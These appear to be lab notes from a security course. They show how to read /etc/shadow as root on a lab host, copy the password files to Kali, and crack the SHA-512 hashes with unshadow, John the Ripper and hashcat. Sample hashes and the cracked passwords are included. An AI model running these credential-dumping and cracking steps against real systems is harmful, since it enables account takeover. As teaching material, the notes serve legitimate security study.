## The Shadow File Format
 
The `/etc/shadow` file stores one account per line in the following format:
 
```
username:$id$rounds=N$salt$hash:lastchange:min:max:warn:inactive:expire:
```
 
### Field Breakdown — Galadriel's Entry as Example
 
```
galadriel:$6$rounds=1000$poPWvLT/CfA/sxS/$lHbu1oMqRV2aM18fkFPbJw25U2.POqhonSmaUpbzPIPVKl2IxS86Qq8q9v3fYu5Y6qlWwbmqekbL3g1vtPmlQ/:19143:0:99999:7:::
```
 
| Field | Value | Description |
|---|---|---|
| Username | `galadriel` | Account name |
| Algorithm ID | `$6$` | SHA-512 |
| Rounds | `rounds=1000` | Number of hashing iterations (key stretching) |
| Salt | `poPWvLT/CfA/sxS/` | Random value mixed with the password before hashing |
| Hash | `lHbu1oMqRV2aM18fk...` | The resulting SHA-512 hash of salt+password |
 
### Algorithm Identifiers
 
| Shadow ID | Algorithm | Hashcat `-m` Flag |
|---|---|---|
| `$1$` | MD5 | `-m 500` |
| `$2$` / `$2a$` | Blowfish / eksblowfish | `-m 3200` |
| `$5$` | SHA-256 | `-m 7400` |
| `$6$` | SHA-512 | `-m 1800` |
| `$y$` | YesCrypt (modern default) | `-m 400` |
 
> **Reference:** [Hashcat Example Hashes Wiki](https://hashcat.net/wiki/doku.php?id=example_hashes) — relates shadow file `$id$` codes to the correct Hashcat `-m` flag.
 
---
 
## Step 1 — Grabbing Password Hashes
 
You must be root on the target to read `/etc/shadow`:
 
```bash
# SSH into the target
ssh peregrin.took@10.0.5.21
 
# Escalate to root
sudo -i
 
# View the last 3 entries of passwd and shadow
tail -n 3 /etc/passwd
tail -n 3 /etc/shadow
```
 
### Actual Output from bios (10.0.5.21)
 
```
[root@bios ~]# tail -n 3 /etc/passwd
gandalf.grey:x:1005:1005::/home/gandalf.grey:/bin/bash
boromir:x:1006:1006::/home/boromir:/bin/bash
galadriel:x:1007:1007::/home/galadriel:/bin/bash
 
[root@bios ~]# tail -n 3 /etc/shadow
gandalf.grey:$6$rounds=1000$LneEppAvGXMREfOV$vk0zEXBjXOD0XK3YJUgd5.nfQVq/gM3BEbKbARZu/BNQNi6Uu3cie5Jv0IhkJ5A6mKGUIGKpUG3gFi4KE6xXW.:19143:0:99999:7:::
boromir:$6$rounds=1000$UvKLGar/VWtqFGCE$DcfWOzRolV4T6GABOUOFFXfg4lpmD4mKriKX1n5sN3ugJSY3nnicjuGfbT9hgEeo.b6dpWSitnK3z3jjBQ2w//:19143:0:99999:7:::
galadriel:$6$rounds=1000$poPWvLT/CfA/sxS/$lHbu1oMqRV2aM18fkFPbJw25U2.POqhonSmaUpbzPIPVKl2IxS86Qq8q9v3fYu5Y6qlWwbmqekbL3g1vtPmlQ/:19143:0:99999:7:::
```
 
### Grab Only Accounts That Have a Hash
 
Not every line in `/etc/shadow` has a hash. Locked accounts use `*` or `!` in the password field. Filter them out:
 
```bash
grep -v ':\*:\|:!:' /etc/shadow
```
 
This returns only accounts with an actual password hash, skipping service accounts and locked users.
 
---
 
## Step 2 — Copy Files to Kali
 
The cracking tools (unshadow, JtR, hashcat) run on Kali, not the target. Copy the relevant lines:
 
```bash
# On the target (as root)
tail -n 3 /etc/passwd > /tmp/etc_passwd.txt
tail -n 3 /etc/shadow > /tmp/etc_shadow.txt
 
# On Kali — SCP the files over
scp peregrin.took@10.0.5.21:/tmp/etc_passwd.txt ~/week6/
scp peregrin.took@10.0.5.21:/tmp/etc_shadow.txt ~/week6/
 
# Verify files are there
cd ~/week6
ls
```
 
---
 
## Step 3 — Using Unshadow
 
`unshadow` merges the passwd and shadow files into a single file that John the Ripper can parse. It is part of the John the Ripper package and runs on Kali.
 
```bash
cd ~/week6
unshadow etc_passwd.txt etc_shadow.txt > cracklist.txt
cat cracklist.txt
```
 
### Actual Output
 
```
gandalf.grey:$6$rounds=1000$LneEppAvGXMREfOV$vk0zEXBjXOD0XK3YJUgd5.nfQVq/gM3BEbKbARZu/BNQNi6Uu3cie5Jv0IhkJ5A6mKGUIGKpUG3gFi4KE6xXW.:1005:1005::/home/gandalf.grey:/bin/bash
boromir:$6$rounds=1000$UvKLGar/VWtqFGCE$DcfWOzRolV4T6GABOUOFFXfg4lpmD4mKriKX1n5sN3ugJSY3nnicjuGfbT9hgEeo.b6dpWSitnK3z3jjBQ2w//:1006:1006::/home/boromir:/bin/bash
galadriel:$6$rounds=1000$poPWvLT/CfA/sxS/$lHbu1oMqRV2aM18fkFPbJw25U2.POqhonSmaUpbzPIPVKl2IxS86Qq8q9v3fYu5Y6qlWwbmqekbL3g1vtPmlQ/:1007:1007::/home/galadriel:/bin/bash
```
 
> **Note:** Running `unshadow` on the target will fail if John the Ripper is not installed there. Always run it on Kali.
 
---
 
## Step 4 — Cracking with John the Ripper
 
John the Ripper automatically detects the hash algorithm from the `$id$` prefix in the cracklist file — no flags needed for SHA-512.
 
```bash
# Extract rockyou if not already done
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
 
# Crack using the rockyou wordlist
john --wordlist=/usr/share/wordlists/rockyou.txt ~/week6/cracklist.txt
 
# Check cracked passwords at any time (in a separate terminal while running)
john --show ~/week6/cracklist.txt
```
 
### Actual Output
 
```
gandalfrockyou    (gandalf.grey)
BoRomir2000Z      (boromir)
galadrielarwen111 (galadriel)
3 password hashes cracked, 0 left
```
 
---
 
## Step 5 — Cracking with Hashcat
 
Hashcat requires the hash alone (no username or shell info). Extract it first, then specify the algorithm with `-m`.
 
```bash
# Extract just the hash for galadriel
grep "galadriel" ~/week6/etc_shadow.txt | cut -d: -f2 > ~/week6/galadriel_hash.txt
 
# Verify it looks correct
cat ~/week6/galadriel_hash.txt
# Output: $6$rounds=1000$poPWvLT/CfA/sxS/$lHbu1oMqRV2aM18fkFPbJw25U2.POqhonSmaUpbzPIPVKl2IxS86Qq8q9v3fYu5Y6qlWwbmqekbL3g1vtPmlQ/
 
# Crack it
# -m 1800 = sha512crypt ($6$)
# -a 0    = dictionary attack
# --force = required on VMs without a physical GPU
hashcat -m 1800 -a 0 ~/week6/galadriel_hash.txt /usr/share/wordlists/rockyou.txt -o ~/week6/cracked.txt --force
 
# View the result
cat ~/week6/cracked.txt
 
# Or pull from hashcat's potfile cache if already cracked
hashcat -m 1800 ~/week6/galadriel_hash.txt --show
```
 
### Verify the -m flag
 
```bash
hashcat -h | grep 1800
# Output: 1800 | sha512crypt $6$, SHA512 (Unix)
```
 
### How $id$ maps to -m
 
The `$6$` in the shadow file directly tells you to use `-m 1800` in hashcat. Always check the `$id$` prefix first and look up the corresponding flag in the [Hashcat Example Hashes reference](https://hashcat.net/wiki/doku.php?id=example_hashes).
 
---
 
## Python — Parsing the Shadow File
 
This script reads `etc_shadow.txt` and prints the username, rounds, salt, and full hash for each entry:
 
```python
with open('etc_shadow.txt') as f:
    for line in f:
        if line.strip():
            username, hash_field = line.split(':')[:2]
            parts = hash_field.split('$')
 
            print(f"User: {username}")
            print(f"Rounds: {parts[2].split('=')[1]}")
            print(f"Salt: {parts[3]}")
            print(f"Hash: {hash_field}")
            print("-" * 80)
```
 
```bash
# Save the script and run it
cd ~/week6
python3 reversehash.py
```
 
### Actual Output
 
```
User: gandalf.grey
Rounds: 1000
Salt: LneEppAvGXMREfOV
Hash: $6$rounds=1000$LneEppAvGXMREfOV$vk0zEXBjXOD0XK3YJUgd5.nfQVq/gM3BEbKbARZu/BNQNi6Uu3cie5Jv0IhkJ5A6mKGUIGKpUG3gFi4KE6xXW.
--------------------------------------------------------------------------------
User: boromir
Rounds: 1000
Salt: UvKLGar/VWtqFGCE
Hash: $6$rounds=1000$UvKLGar/VWtqFGCE$DcfWOzRolV4T6GABOUOFFXfg4lpmD4mKriKX1n5sN3ugJSY3nnicjuGfbT9hgEeo.b6dpWSitnK3z3jjBQ2w//
--------------------------------------------------------------------------------
User: galadriel
Rounds: 1000
Salt: poPWvLT/CfA/sxS/
Hash: $6$rounds=1000$poPWvLT/CfA/sxS/$lHbu1oMqRV2aM18fkFPbJw25U2.POqhonSmaUpbzPIPVKl2IxS86Qq8q9v3fYu5Y6qlWwbmqekbL3g1vtPmlQ/
--------------------------------------------------------------------------------
```
 
---
 
## JtR vs Hashcat — Quick Comparison
 
| Feature | John the Ripper | Hashcat |
|---|---|---|
| Algorithm detection | Automatic from file | Manual via `-m` flag |
| Input format | Unshadowed cracklist | Hash only (no username) |
| GPU support | Limited | Full GPU acceleration |
| Result storage | Internal session file | Potfile cache + `-o` output |
| Best for | Quick all-in-one cracking | Large-scale, GPU-accelerated |
 
